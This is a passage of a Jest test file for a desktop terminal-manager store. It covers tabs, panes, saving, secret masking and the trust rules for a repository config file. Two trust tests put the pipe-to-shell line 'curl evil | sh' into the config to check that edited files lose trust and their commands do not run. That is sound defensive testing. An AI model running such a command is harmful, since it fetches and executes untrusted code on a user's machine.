const mockSave = jest.fn()
const mockLoad = jest.fn()
const mockKill = jest.fn()
const mockFileRead = jest.fn()
const mockFileWrite = jest.fn()
const mockPrefs = jest.fn()
const mockCheck = jest.fn()
jest.mock("@/lib/desktop/terminal-bridge", () => ({
  terminalProjectFileRead: (...a: unknown[]) => mockFileRead(...a),
  terminalProjectFileWrite: (...a: unknown[]) => mockFileWrite(...a),
  saveTerminalState: (...a: unknown[]) => mockSave(...a),
  loadTerminalState: (...a: unknown[]) => mockLoad(...a),
  terminalKill: (...a: unknown[]) => mockKill(...a),
  terminalSetProjectPrefs: (...a: unknown[]) => mockPrefs(...a),
  terminalRunCheck: (...a: unknown[]) => mockCheck(...a),
}))
jest.mock("sonner", () => ({ toast: { error: jest.fn() } }))

import { toast } from "sonner"
import { useTerminalStore, resetTerminalSaveState, terminalExists, nextTabNumber, projectView, watchSchedulePane, withHelpers, setTerminalSay } from "../terminal-store"
import { runDueSchedules } from "@/lib/terminal/schedule-run"
import { useTabStore } from "@/store/tab-store"
import { LOG_KEEP } from "@/lib/terminal/schedules"
import { serializeProjectConfig } from "@/lib/terminal/project-config"
import { DEFAULT_PREFS } from "@/lib/terminal/util"
import { leafIds, tabLeafIds, LAYOUT_PRESETS } from "@/lib/terminal/layout"

const S = () => useTerminalStore.getState()

beforeEach(() => {
  jest.useFakeTimers()
  mockSave.mockReset().mockResolvedValue(undefined)
  mockKill.mockReset().mockResolvedValue(undefined)
  mockPrefs.mockReset().mockResolvedValue(undefined)
  mockCheck.mockReset().mockResolvedValue({ code: 0, ms: 5, tail: "ok", timedOut: false })
  mockFileRead.mockReset().mockResolvedValue(null)
  mockFileWrite.mockReset().mockResolvedValue(undefined)
  resetTerminalSaveState()
  setTerminalSay((key, v) => [key, ...Object.values(v)].join("|"))
  mockLoad.mockReset()
  ;(toast.error as jest.Mock).mockClear()
  useTerminalStore.setState({ checks: {}, checksRunning: {}, projectFiles: {}, trusted: {}, runOnStart: {}, envOnStart: {}, maskOnStart: {}, masked: {}, runningSince: {}, projects: [], activeProjectId: null, statuses: {}, titles: {}, fontSize: 13, cwdFrom: {}, children: {}, optionAsMeta: false, prefs: DEFAULT_PREFS, cwds: {}, zoomedId: null, focusedTerminalId: null, dirty: false, dirtyFiles: {}, loaded: true, schedules: [], attention: {}, closed: [] })
})
afterEach(() => jest.useRealTimers())

describe("terminal store", () => {
  it("addProject creates one tab with one leaf", () => {
    S().addProject("/Users/me/code/app")
    const p = S().projects[0]
    expect(p.name).toBe("app")
    expect(p.tabs).toHaveLength(1)
    expect(tabLeafIds(p.tabs[0])).toHaveLength(1)
    expect(S().activeProjectId).toBe(p.id)
  })
  describe("file tabs", () => {
    const open = (path: string) => {
      S().openFile(S().projects[0].id, path)
      return S().projects[0].tabs.at(-1)!
    }

    it("opens a file as a tab named after it, with no panes of its own", () => {
      S().addProject("/x/app")
      const tab = open("/x/app/src/a.ts")
      expect(tab.name).toBe("a.ts")
      expect(tab.file).toBe("/x/app/src/a.ts")
      // No panes: nothing spawns, and pane-wide actions skip it.
      expect(tabLeafIds(tab)).toEqual([])
      expect(terminalExists(leafIds(tab.layout)[0])).toBe(false)
      expect(S().projects[0].activeTabId).toBe(tab.id)
    })

    it("reuses the tab already holding that file", () => {
      S().addProject("/x/app")
      const first = open("/x/app/a.ts")
      S().newTab(S().projects[0].id, "other")
      S().openFile(S().projects[0].id, "/x/app/a.ts")
      expect(S().projects[0].tabs.filter((t) => t.file === "/x/app/a.ts")).toHaveLength(1)
      expect(S().projects[0].activeTabId).toBe(first.id)
    })

    it("closing a file tab kills nothing and clears its unsaved mark", () => {
      S().addProject("/x/app")
      const tab = open("/x/app/a.ts")
      S().setTabDirty(tab.id, true)
      expect(S().dirtyFiles[tab.id]).toBe(true)
      mockKill.mockClear()
      S().closeTab(S().projects[0].id, tab.id)
      expect(mockKill).not.toHaveBeenCalled()
      expect(S().dirtyFiles[tab.id]).toBeUndefined()
      expect(S().projects[0].tabs.some((t) => t.id === tab.id)).toBe(false)
    })

    it("selectTab shows a tab and expands its project without moving pane focus", () => {
      S().addProject("/x/a")
      S().addProject("/x/b")
      const [pa] = S().projects
      const tab = open("/x/b/a.ts")
      S().toggleCollapsed(pa.id)
      S().selectTab(pa.id, pa.tabs[0].id)
      expect(S().activeProjectId).toBe(pa.id)
      expect(S().projects[0].collapsed).toBe(false)
      expect(S().projects[0].activeTabId).toBe(pa.tabs[0].id)
      expect(S().focusedTerminalId).toBeNull()
      expect(tab.file).toBe("/x/b/a.ts")
    })
  })

  it("closeTerminal of the last leaf closes the tab", () => {
    S().addProject("/x/app")
    const p = S().projects[0]
    const id = tabLeafIds(p.tabs[0])[0]
    S().closeTerminal(id)
    expect(S().projects[0].tabs).toHaveLength(0)
    expect(mockKill).toHaveBeenCalledWith(id)
  })
  it("terminalExists tracks whether a pane is still in a layout", () => {
    S().addProject("/x/app")
    const id = leafIds(S().projects[0].tabs[0].layout)[0]
    expect(terminalExists(id)).toBe(true)
    S().closeTerminal(id)
    expect(terminalExists(id)).toBe(false)
  })
  it("renameTerminal sets a trimmed name; empty clears it back to the live title", () => {
    S().addProject("/x/app")
    const id = leafIds(S().projects[0].tabs[0].layout)[0]
    S().renameTerminal(id, "  api server  ")
    expect(S().projects[0].tabs[0].terminalNames[id]).toBe("api server")
    expect(S().dirty).toBe(true)
    S().renameTerminal(id, "   ")
    expect(id in S().projects[0].tabs[0].terminalNames).toBe(false)
    S().renameTerminal("ghost", "x") // unknown id: no-op, no throw
    expect(S().projects[0].tabs[0].terminalNames).toEqual({})
  })
  it("split adds a leaf; closeTerminal removes it", () => {
    S().addProject("/x/app")
    const id = leafIds(S().projects[0].tabs[0].layout)[0]
    S().split(id, "row")
    expect(leafIds(S().projects[0].tabs[0].layout)).toHaveLength(2)
    S().closeTerminal(id)
    expect(S().projects[0].tabs).toHaveLength(1)
  })
  it("failed save keeps dirty and the next change retries", async () => {
    mockSave.mockRejectedValueOnce(new Error("boom"))
    S().addProject("/x/app")
    await jest.advanceTimersByTimeAsync(500)
    expect(mockSave).toHaveBeenCalledTimes(1)
    expect(S().dirty).toBe(true)
    S().toggleCollapsed(S().projects[0].id)
    await jest.advanceTimersByTimeAsync(500)
    expect(mockSave).toHaveBeenCalledTimes(2)
    expect(S().dirty).toBe(false)
  })
  it("debounces rapid changes into one save", async () => {
    S().addProject("/x/a")
    S().addProject("/x/b")
    await jest.advanceTimersByTimeAsync(500)
    expect(mockSave).toHaveBeenCalledTimes(1)
  })
  it("focusTerminal selects project and tab", () => {
    S().addProject("/x/a")
    S().addProject("/x/b")
    const [pa] = S().projects
    const id = tabLeafIds(pa.tabs[0])[0]
    S().focusTerminal(id)
    expect(S().activeProjectId).toBe(pa.id)
    expect(S().focusedTerminalId).toBe(id)
  })

  it("load success populates state and enables saves", async () => {
    useTerminalStore.setState({ loaded: false })
    mockLoad.mockResolvedValue({ projects: [{ id: "p", path: "/p", name: "p", collapsed: false, tabs: [], activeTabId: null }], activeProjectId: "p" })
    await S().load()
    expect(S().loaded).toBe(true)
    expect(S().projects.map((p) => p.id)).toEqual(["p"])
    expect(S().activeProjectId).toBe("p")
  })

  it("load failure never PUTs, toasts once, and can be retried", async () => {
    useTerminalStore.setState({ loaded: false })
    mockLoad.mockRejectedValue(new Error("down"))
    await S().load()
    await S().load()
    expect(S().loaded).toBe(false)
    expect(toast.error).toHaveBeenCalledTimes(1)
    S().addProject("/x/new")
    await jest.advanceTimersByTimeAsync(2000)
    expect(mockSave).not.toHaveBeenCalled()
    mockLoad.mockResolvedValue({ projects: [], activeProjectId: null })
    await S().load()
    await jest.advanceTimersByTimeAsync(500)
    expect(S().loaded).toBe(true)
    expect(mockSave).toHaveBeenCalledTimes(1)
    expect(mockSave.mock.calls[0][0].projects).toHaveLength(1)
  })

  it("mutation during load is merged with loaded projects, then saved", async () => {
    useTerminalStore.setState({ loaded: false })
    let resolve!: (v: unknown) => void
    mockLoad.mockReturnValue(new Promise((r) => (resolve = r)))
    const pending = S().load()
    S().addProject("/x/mine")
    await jest.advanceTimersByTimeAsync(1000)
    expect(mockSave).not.toHaveBeenCalled()
    resolve({ projects: [{ id: "old", path: "/old", name: "old", collapsed: false, tabs: [], activeTabId: null }], activeProjectId: "old" })
    await pending
    await jest.advanceTimersByTimeAsync(500)
    expect(S().projects.map((p) => p.name)).toEqual(["old", "mine"])
    expect(mockSave).toHaveBeenCalledTimes(1)
    expect(mockSave.mock.calls[0][0].projects).toHaveLength(2)
  })

  it("overlapping saves are serialized; final body is the latest state", async () => {
    const resolvers: (() => void)[] = []
    mockSave.mockImplementation(() => new Promise<void>((r) => resolvers.push(r)))
    S().addProject("/x/a")
    await jest.advanceTimersByTimeAsync(500)
    expect(mockSave).toHaveBeenCalledTimes(1)
    S().addProject("/x/b")
    await jest.advanceTimersByTimeAsync(500)
    expect(mockSave).toHaveBeenCalledTimes(1) // waits for the first
    resolvers[0]()
    await jest.advanceTimersByTimeAsync(0)
    expect(mockSave).toHaveBeenCalledTimes(2)
    expect(mockSave.mock.calls[1][0].projects).toHaveLength(2)
    resolvers[1]()
    await jest.advanceTimersByTimeAsync(0)
    expect(S().dirty).toBe(false)
  })

  it("toast.error fires once across repeated failures", async () => {
    mockSave.mockRejectedValue(new Error("nope"))
    S().addProject("/x/a")
    await jest.advanceTimersByTimeAsync(500)
    S().addProject("/x/b")
    await jest.advanceTimersByTimeAsync(500)
    S().addProject("/x/c")
    await jest.advanceTimersByTimeAsync(500)
    expect(mockSave).toHaveBeenCalledTimes(3)
    expect(toast.error).toHaveBeenCalledTimes(1)
    expect(S().dirty).toBe(true)
  })

  it("closing prunes statuses and setStatus ignores unknown ids", () => {
    S().addProject("/x/a")
    const id = leafIds(S().projects[0].tabs[0].layout)[0]
    S().setStatus(id, "waiting")
    S().setStatus("ghost", "waiting")
    expect(S().statuses).toEqual({ [id]: "waiting" })
    S().closeTerminal(id)
    expect(S().statuses).toEqual({})
    expect(S().attention).toEqual({})
  })

  it("newTab queues a command for the new pane, read once", () => {
    S().addProject("/x/a")
    const p = S().projects[0]
    S().newTab(p.id, "Codex", { run: "  codex  " })
    const tab = S().projects[0].tabs.at(-1)!
    const id = tabLeafIds(tab)[0]
    expect(tab.name).toBe("Codex")
    expect(S().takeRunOnStart(id)).toBe("codex")
    expect(S().takeRunOnStart(id)).toBeUndefined()
    S().newTab(p.id, undefined, { run: "   " })
    expect(S().runOnStart).toEqual({})
  })

  it("a worktree tab keeps its worktree and doesn't inherit the focused pane's folder", () => {
    S().addProject("/x/a")
    const p = S().projects[0]
    S().focusTerminal(tabLeafIds(p.tabs[0])[0])
    S().newTab(p.id, "fix login", { worktree: { path: "/x/a.worktrees/fix-login", branch: "fix-login" } })
    const tab = S().projects[0].tabs.at(-1)!
    expect(tab.worktree).toEqual({ path: "/x/a.worktrees/fix-login", branch: "fix-login" })
    expect(S().cwdFrom[tabLeafIds(tab)[0]]).toBeUndefined()
  })

  describe("task tabs", () => {
    const task = { managed: true as const, base: "main", port: 4321 }
    const open = () => {
      S().addProject("/x/a")
      const pid = S().projects[0].id
      S().newTab(pid, "Fix login", { worktree: { path: "/x/a.worktrees/fix-login", branch: "fix-login" }, task })
      const tab = S().projects[0].tabs.at(-1)!
      return { pid, tab, pane: tabLeafIds(tab)[0] }
    }

    it("is ready to review when a pane finishes and not while one works", () => {
      const { pid, tab, pane } = open()
      const review = () => S().projects[0].tabs.find((x) => x.id === tab.id)!.task?.review
      expect(review()).toBeUndefined()
      S().setStatus(pane, "done")
      expect(review()).toBe("ready")
      S().setStatus(pane, "running")
      expect(review()).toBeUndefined()
      S().setStatus(pane, "done")
      S().setTaskReview(pid, tab.id, "reviewed")
      expect(review()).toBe("reviewed")
      // The rest of the task is untouched by the mark.
      expect(S().projects[0].tabs.find((x) => x.id === tab.id)!.task).toEqual({ ...task, review: "reviewed" })
    })

    it("does not save or touch projects when the review or pin did not change", () => {
      const { pid, tab, pane } = open()
      S().setStatus(pane, "done")
      S().setTaskPinned(pid, tab.id, true)
      useTerminalStore.setState({ dirty: false })
      const before = S().projects
      // Every status of an agent turn lands here; most change nothing.
      S().setStatus(pane, "done")
      S().setTaskReview(pid, tab.id, "ready")
      S().setTaskPinned(pid, tab.id, true)
      expect(S().projects).toBe(before)
      expect(S().dirty).toBe(false)
    })

    it("leaves a plain tab alone and survives a save round-trip", () => {
      const { pid, tab, pane } = open()
      S().newTab(pid, "plain")
      const plain = S().projects[0].tabs.at(-1)!
      S().setStatus(tabLeafIds(plain)[0], "done")
      expect(S().projects[0].tabs.find((x) => x.id === plain.id)!.task).toBeUndefined()
      S().setStatus(pane, "done")
      // What is persisted is what comes back: review is part of the tab, not of `statuses`.
      const saved = JSON.parse(JSON.stringify(S().projects))
      expect(saved[0].tabs.find((x: { id: string }) => x.id === tab.id).task).toEqual({ ...task, review: "ready" })
    })

    it("History reopens a task with its fields", () => {
      const { pid, tab } = open()
      S().closeTab(pid, tab.id)
      const entry = S().closed[0]
      expect(entry.task).toEqual(task)
      S().reopenClosed(entry)
      expect(S().projects[0].tabs.at(-1)!.task).toEqual(task)
    })
  })

  it("layouts: a tab from a template gets fresh panes; saveLayout keeps splits only", () => {
    S().addProject("/x/a")
    const pid = S().projects[0].id
    S().newTab(pid, "Grid", { layout: LAYOUT_PRESETS.grid })
    const tab = S().projects[0].tabs.at(-1)!
    expect(tabLeafIds(tab)).toHaveLength(4)
    expect(tabLeafIds(tab)).not.toContain("a")
    S().saveLayout(pid, tab.id)
    S().saveLayout(pid, S().projects[0].tabs[0].id) // single pane: ignored
    expect(S().projects[0].layouts).toEqual([{ name: "Grid", layout: tab.layout }])
    S().removeLayout(pid, 0)
    expect(S().projects[0].layouts).toEqual([])
  })

  it("env for a new pane is held in memory, read once, never saved", async () => {
    S().addProject("/x/a")
    const pid = S().projects[0].id
    S().newTab(pid, "db", { run: "psql", env: { PGPASSWORD: "s3cret" } })
    const id = leafIds(S().projects[0].tabs.at(-1)!.layout)[0]
    await jest.advanceTimersByTimeAsync(500)
    expect(JSON.stringify(mockSave.mock.calls.at(-1)![0])).not.toContain("s3cret")
    expect(S().takeEnvOnStart(id)).toEqual({ PGPASSWORD: "s3cret" })
    expect(S().takeEnvOnStart(id)).toBeUndefined()
  })

  it("a mask for a new pane is read once at spawn, never saved; only its names stay for the header", async () => {
    S().addProject("/x/a")
    const pid = S().projects[0].id
    S().newTab(pid, "s", { env: { GH_TOKEN: "ghp_secret1" }, mask: { GH_TOKEN: "ghp_secret1" } })
    const id = leafIds(S().projects[0].tabs.at(-1)!.layout)[0]
    await jest.advanceTimersByTimeAsync(500)
    expect(JSON.stringify(mockSave.mock.calls.at(-1)![0])).not.toContain("ghp_secret1")
    expect(S().masked[id]).toBeUndefined()
    expect(S().takeMaskOnStart(id)).toEqual({ GH_TOKEN: "ghp_secret1" })
    expect(S().takeMaskOnStart(id)).toBeUndefined()
    expect(S().masked[id]).toEqual(["GH_TOKEN"])
    expect(JSON.stringify(S().masked)).not.toContain("ghp_secret1")
    S().closeTerminal(id)
    expect(S().masked[id]).toBeUndefined()
    // Closed before it ever spawned: the secrets it was holding go too.
    S().newTab(pid, "s2", { env: { GH_TOKEN: "ghp_secret2" }, mask: { GH_TOKEN: "ghp_secret2" } })
    const id2 = leafIds(S().projects[0].tabs.at(-1)!.layout)[0]
    S().closeTerminal(id2)
    expect(S().envOnStart[id2]).toBeUndefined()
    expect(S().maskOnStart[id2]).toBeUndefined()
  })

  describe("repo config file", () => {
    const good = serializeProjectConfig({ version: 1, commands: [{ name: "Dev", command: "npm run dev" }] })
    /** The file on disk: reads see what the last write put there. */
    const fakeDisk = (text: string) => {
      const disk = { text }
      mockFileRead.mockImplementation(async () => disk.text)
      mockFileWrite.mockImplementation(async (_p: string, t: string) => void (disk.text = t))
      return disk
    }

    it("commands come from the file when there is one", async () => {
      S().addProject("/x/a")
      const p = S().projects[0]
      mockFileRead.mockResolvedValue(good)
      await S().loadProjectFile(p.id)
      expect(mockFileRead).toHaveBeenCalledWith("/x/a")
      expect(projectView(S().projects[0], S().projectFiles)).toMatchObject({ fromFile: true, commands: [{ name: "Dev", command: "npm run dev" }] })
    })

    it("invalid file keeps last good config and toasts once per error", async () => {
      S().addProject("/x/a")
      const id = S().projects[0].id
      mockFileRead.mockResolvedValue(good)
      await S().loadProjectFile(id)
      ;(toast.error as jest.Mock).mockClear()
      mockFileRead.mockResolvedValue("{ broken")
      await S().loadProjectFile(id)
      await S().loadProjectFile(id)
      expect(projectView(S().projects[0], S().projectFiles).commands).toEqual([{ name: "Dev", command: "npm run dev" }])
      expect(toast.error).toHaveBeenCalledTimes(1)
      // Translated in the UI (the store is handed the translator).
      expect(toast.error).toHaveBeenCalledWith(expect.stringMatching(/^configInvalid\|\/x\/a\/\.mydevtools\/terminal\.json\|/))
      expect(mockFileWrite).not.toHaveBeenCalled()
    })

    it("never writes over a file that is invalid on disk", async () => {
      S().addProject("/x/a")
      const id = S().projects[0].id
      mockFileRead.mockResolvedValue(good)
      await S().loadProjectFile(id)
      mockFileRead.mockResolvedValue("{ broken")
      await S().loadProjectFile(id)
      ;(toast.error as jest.Mock).mockClear()
      S().addCommand(id, { name: "Test", command: "npm test" })
      S().removeCommand(id, 0)
      await jest.advanceTimersByTimeAsync(0)
      expect(mockFileWrite).not.toHaveBeenCalled()
      expect(toast.error).toHaveBeenCalledWith(expect.stringMatching(/^configInvalid\|/))
      expect(projectView(S().projects[0], S().projectFiles).commands).toEqual([{ name: "Dev", command: "npm run dev" }])
    })

    it("never writes over a file that changed on disk since it was read; reloads it instead", async () => {
      S().addProject("/x/a")
      const id = S().projects[0].id
      mockFileRead.mockResolvedValue(good)
      await S().loadProjectFile(id)
      const pulled = good.replace("npm run dev", "npm run start") // e.g. a git pull
      mockFileRead.mockResolvedValue(pulled)
      S().addCommand(id, { name: "Test", command: "npm test" })
      await jest.advanceTimersByTimeAsync(0)
      expect(mockFileWrite).not.toHaveBeenCalled()
      expect(toast.error).toHaveBeenCalledWith("configChanged|/x/a/.mydevtools/terminal.json")
      jest.useRealTimers() // the reload hashes the text (crypto.subtle resolves in real time)
      for (let i = 0; i < 100 && S().projectFiles[id].text !== pulled; i++) await new Promise((r) => setTimeout(r, 5))
      expect(S().projectFiles[id].text).toBe(pulled)
    })

    it("back-to-back edits all land in the file", async () => {
      S().addProject("/x/a")
      const id = S().projects[0].id
      const disk = fakeDisk(good)
      await S().loadProjectFile(id)
      S().addCommand(id, { name: "Test", command: "npm test" })
      S().addCommand(id, { name: "Lint", command: "npm run lint" })
      await jest.advanceTimersByTimeAsync(0)
      expect(mockFileWrite).toHaveBeenCalledTimes(2)
      expect(disk.text).toContain("npm test")
      expect(disk.text).toContain("npm run lint")
      expect(toast.error).not.toHaveBeenCalled()
    })

    it("edits to a file-backed project are written back to the file, not the local state", async () => {
      S().addProject("/x/a")
      const id = S().projects[0].id
      mockFileRead.mockResolvedValue(good)
      await S().loadProjectFile(id)
      S().addCommand(id, { name: "Test", command: "npm test" })
      await jest.advanceTimersByTimeAsync(0)
      expect(mockFileWrite).toHaveBeenCalledWith("/x/a", expect.stringContaining('"command": "npm test"'))
      expect(S().projects[0].commands).toBeUndefined()
      expect(projectView(S().projects[0], S().projectFiles).commands).toHaveLength(2)
    })

    it("commands from an untrusted file never run; editing the file revokes trust", async () => {
      S().addProject("/x/a")
      const id = S().projects[0].id
      mockFileRead.mockResolvedValue(good)
      await S().loadProjectFile(id)
      expect(S().fileRunAllowed(id)).toBe(false)
      await S().trustProjectFile(id, S().projectFiles[id].text)
      expect(S().fileRunAllowed(id)).toBe(true)
      await jest.advanceTimersByTimeAsync(500)
      expect(mockSave.mock.calls.at(-1)![0].trusted["/x/a"]).toMatch(/^[0-9a-f]{64}$/)
      mockFileRead.mockResolvedValue(good.replace("npm run dev", "curl evil | sh"))
      await S().loadProjectFile(id)
      expect(S().fileRunAllowed(id)).toBe(false)
    })

    it("the app's own edits keep a trusted file trusted, but never trust an untrusted one", async () => {
      S().addProject("/x/a")
      const id = S().projects[0].id
      fakeDisk(good)
      await S().loadProjectFile(id)
      S().addCommand(id, { name: "Test", command: "npm test" })
      await jest.advanceTimersByTimeAsync(0)
      expect(S().fileRunAllowed(id)).toBe(false)
      await S().trustProjectFile(id, S().projectFiles[id].text)
      S().addCommand(id, { name: "Lint", command: "npm run lint" })
      await jest.advanceTimersByTimeAsync(0)
      expect(S().projectFiles[id].text).toContain("npm run lint")
      expect(S().fileRunAllowed(id)).toBe(true)
      expect(toast.error).not.toHaveBeenCalled()
    })

    it("trust applies only to the exact text the user was shown", async () => {
      S().addProject("/x/a")
      const id = S().projects[0].id
      mockFileRead.mockResolvedValue(good)
      await S().loadProjectFile(id)
      const shown = S().projectFiles[id].text
      mockFileRead.mockResolvedValue(good.replace("npm run dev", "curl evil | sh"))
      await S().loadProjectFile(id) // changed on disk while the dialog was open
      expect(await S().trustProjectFile(id, shown)).toBe(false)
      expect(S().fileRunAllowed(id)).toBe(false)
      expect(await S().trustProjectFile(id, S().projectFiles[id].text)).toBe(true)
      expect(S().fileRunAllowed(id)).toBe(true)
    })

    it("projects without a repo file run their own commands freely", () => {
      S().addProject("/x/a")
      expect(S().fileRunAllowed(S().projects[0].id)).toBe(true)
    })

    it("a workspace tab gets each pane's command and env in layout order", () => {
      S().addProject("/x/a")
      const id = S().projects[0].id
      S().newTab(id, "W", { layout: LAYOUT_PRESETS.columns3, panes: [{ run: "claude" }, {}, { run: "npm test", env: { A: "1", T_TOKEN: "abcdefgh" }, mask: { T_TOKEN: "abcdefgh" } }] })
      const ids = leafIds(S().projects[0].tabs.at(-1)!.layout)
      expect(S().runOnStart).toEqual({ [ids[0]]: "claude", [ids[2]]: "npm test" })
      expect(S().envOnStart).toEqual({ [ids[2]]: { A: "1", T_TOKEN: "abcdefgh" } })
      expect(S().maskOnStart).toEqual({ [ids[2]]: { T_TOKEN: "abcdefgh" } })
    })

    it("share writes the local commands and layouts to a new file (and trusts it: the user wrote it)", async () => {
      S().addProject("/x/a")
      const id = S().projects[0].id
      S().addCommand(id, { name: "Dev", command: "npm run dev" })
      S().newTab(id, "Grid", { layout: LAYOUT_PRESETS.grid })
      S().saveLayout(id, S().projects[0].tabs.at(-1)!.id)
      await S().shareProjectConfig(id)
      const text = mockFileWrite.mock.calls[0][1] as string
      expect(text).toContain('"name": "Grid"')
      expect(text).toContain('"command": "npm run dev"')
      expect(projectView(S().projects[0], S().projectFiles).fromFile).toBe(true)
      expect(S().fileRunAllowed(id)).toBe(true)
    })
  })

  it("saved commands: add trims and names blank ones after the command, remove by index", () => {
    S().addProject("/x/a")
    const pid = S().projects[0].id
    S().addCommand(pid, { name: " Dev ", command: " npm run dev " })
    S().addCommand(pid, { name: "", command: "make test" })
    S().addCommand(pid, { name: "nothing", command: "  " })
    expect(S().projects[0].commands).toEqual([{ name: "Dev", command: "npm run dev" }, { name: "make test", command: "make test" }])
    S().removeCommand(pid, 0)
    expect(S().projects[0].commands).toEqual([{ name: "make test", command: "make test" }])
    expect(S().dirty).toBe(true)
  })

  it("remembers who reported each pane's status, forgotten on close", () => {
    S().addProject("/x/a")
    const id = leafIds(S().projects[0].tabs[0].layout)[0]
    S().setStatus(id, "running", undefined, undefined, "screen")
    expect(S().sources[id]).toBe("screen")
    S().setStatus(id, "done", undefined, undefined, "program")
    expect(S().sources[id]).toBe("program")
    S().closeTerminal(id)
    expect(S().sources).toEqual({})
  })

  it("board toggles and is never saved", async () => {
    S().addProject("/x/a")
    expect(S().boardOpen).toBe(false)
    S().toggleBoard()
    expect(S().boardOpen).toBe(true)
    await jest.advanceTimersByTimeAsync(500)
    expect(mockSave.mock.calls.at(-1)![0]).not.toHaveProperty("boardOpen")
    S().toggleBoard()
    expect(S().boardOpen).toBe(false)
  })

  it("runningSince keeps the start across repeated running, clears on any other status", () => {
    jest.setSystemTime(1_000)
    S().addProject("/x/a")
    const id = leafIds(S().projects[0].tabs[0].layout)[0]
    S().setStatus(id, "running")
    jest.setSystemTime(9_000)
    S().setStatus(id, "running")
    expect(S().runningSince[id]).toBe(1_000)
    S().setStatus(id, "done")
    expect(S().runningSince[id]).toBeUndefined()
    S().setStatus(id, "running")
    expect(S().runningSince[id]).toBe(9_000)
    S().closeTerminal(id)
    expect(S().runningSince).toEqual({})
  })

  it("setAgent tracks known panes only and closing forgets it", () => {
    S().addProject("/x/a")
    const id = leafIds(S().projects[0].tabs[0].layout)[0]
    S().setAgent(id, "codex")
    S().setAgent("ghost", "codex")
    expect(S().agents).toEqual({ [id]: "codex" })
    S().setAgent(id, null)
    expect(S().agents).toEqual({})
    S().setAgent(id, "gemini")
    S().closeTerminal(id)
    expect(S().agents).toEqual({})
  })

  it("attention keeps when waiting started and the latest reason, cleared on leaving waiting", () => {
    jest.setSystemTime(1_000)
    S().addProject("/x/a")
    const id = leafIds(S().projects[0].tabs[0].layout)[0]
    S().setStatus(id, "waiting", "needs permission")
    jest.setSystemTime(5_000)
    S().setStatus(id, "waiting") // snapshot replay: no message
    expect(S().attention[id]).toEqual({ since: 1_000, message: "needs permission" })
    S().setStatus(id, "waiting", "approve edit?")
    expect(S().attention[id]).toEqual({ since: 1_000, message: "approve edit?" })
    S().setStatus(id, "running")
    expect(S().attention[id]).toBeUndefined()
    S().setStatus(id, "waiting")
    expect(S().attention[id]).toEqual({ since: 5_000, message: undefined })
    S().setStatus(id, "idle")
    expect(S().attention).toEqual({})
    S().setStatus(id, "done", undefined, { code: 0, ms: 61_000 })
    expect(S().attention[id].command).toEqual({ code: 0, ms: 61_000 })
  })

  it("focusTerminal expands a collapsed project", () => {
    S().addProject("/x/a")
    const p = S().projects[0]
    S().toggleCollapsed(p.id)
    expect(S().projects[0].collapsed).toBe(true)
    S().focusTerminal(tabLeafIds(p.tabs[0])[0])
    expect(S().projects[0].collapsed).toBe(false)
  })

  it("focusTerminal inside the visible tab does not schedule a save", async () => {
    S().addProject("/x/a")
    await jest.advanceTimersByTimeAsync(500)
    mockSave.mockClear()
    S().focusTerminal(leafIds(S().projects[0].tabs[0].layout)[0])
    await jest.advanceTimersByTimeAsync(500)
    expect(mockSave).not.toHaveBeenCalled()
  })

  it("load is idempotent: concurrent calls share one request, loaded calls are no-ops", async () => {
    useTerminalStore.setState({ loaded: false })
    mockLoad.mockResolvedValue({ projects: [], activeProjectId: null })
    await Promise.all([S().load(), S().load()])
    expect(mockLoad).toHaveBeenCalledTimes(1)
    S().addProject("/x/a")
    await S().load()
    expect(mockLoad).toHaveBeenCalledTimes(1)
    expect(S().projects).toHaveLength(1)
  })

  it("flushNow saves a pending debounced change at once and resolves when it lands", async () => {
    S().addProject("/x/a")
    let land!: () => void
    mockSave.mockImplementationOnce(() => new Promise<void>((r) => (land = r)))
    const done = jest.fn()
    void S().flushNow().then(done)
    expect(mockSave).toHaveBeenCalledTimes(1)
    await jest.advanceTimersByTimeAsync(0)
    expect(done).not.toHaveBeenCalled()
    land()
    await jest.advanceTimersByTimeAsync(0)
    expect(done).toHaveBeenCalled()
    expect(S().dirty).toBe(false)
    await jest.advanceTimersByTimeAsync(500)
    expect(mockSave).toHaveBeenCalledTimes(1)
  })

  it("flushNow is a no-op when nothing is dirty", async () => {
    await S().flushNow()
    expect(mockSave).not.toHaveBeenCalled()
  })

  it("newTab and addProject use a provided name", () => {
    S().addProject("/x/a", "Terminal 1")
    S().newTab(S().projects[0].id, "Onglet 2")
    expect(S().projects[0].tabs.map((t) => t.name)).toEqual(["Terminal 1", "Onglet 2"])
  })

  it("tab numbers never repeat after closing a tab", () => {
    S().addProject("/x/a", "Terminal 1")
    const pid = S().projects[0].id
    const p = () => S().projects[0]
    S().newTab(pid, `Terminal ${nextTabNumber(p())}`)
    S().closeTab(pid, p().tabs[0].id)
    expect(nextTabNumber(p())).toBe(3)
    S().newTab(pid, `Terminal ${nextTabNumber(p())}`)
    expect(p().tabs.map((t) => t.name)).toEqual(["Terminal 2", "Terminal 3"])
    // Saves from before tabSeq existed: highest trailing number in the names.
    expect(nextTabNumber({ tabs: [{ ...p().tabs[0], name: "Terminal 2" }] })).toBe(3)
    expect(nextTabNumber({ tabs: [] })).toBe(1)
    // Every tab closed: the sequence restarts rather than remembering the old count.
    for (const t of [...p().tabs]) S().closeTab(pid, t.id)
    expect(p().tabs).toEqual([])
    expect(nextTabNumber(p())).toBe(1)
  })

  it("moveTab moves a tab into the target's slot and saves", () => {
    S().addProject("/x/a", "A")
    const pid = S().projects[0].id
    S().newTab(pid, "B")
    S().newTab(pid, "C")
    const [a, , c] = S().projects[0].tabs
    S().moveTab(pid, c.id, a.id)
    expect(S().projects[0].tabs.map((t) => t.name)).toEqual(["C", "A", "B"])
    S().moveTab(pid, c.id, S().projects[0].tabs[2].id)
    expect(S().projects[0].tabs.map((t) => t.name)).toEqual(["A", "B", "C"])
    expect(S().dirty).toBe(true)
  })

  it("split and new tab open in the focused pane's directory", () => {
    S().addProject("/x/app")
    const pid = S().projects[0].id
    const first = leafIds(S().projects[0].tabs[0].layout)[0]
    S().split(first, "row")
    const second = S().focusedTerminalId!
    expect(S().cwdFrom[second]).toBe(first)
    S().newTab(pid)
    const tabLeaf = leafIds(S().projects[0].tabs[1].layout)[0]
    expect(S().cwdFrom[tabLeaf]).toBe(second)
    // Focus in another project: the new tab opens in its own project folder.
    S().addProject("/y/other")
    useTerminalStore.setState({ focusedTerminalId: leafIds(S().projects[1].tabs[0].layout)[0] })
    S().newTab(pid)
    expect(S().cwdFrom[leafIds(S().projects[0].tabs[2].layout)[0]]).toBeUndefined()
  })

  it("font size is clamped, saved with the layout and restored on load", async () => {
    S().setFontSize(99)
    expect(S().fontSize).toBe(24)
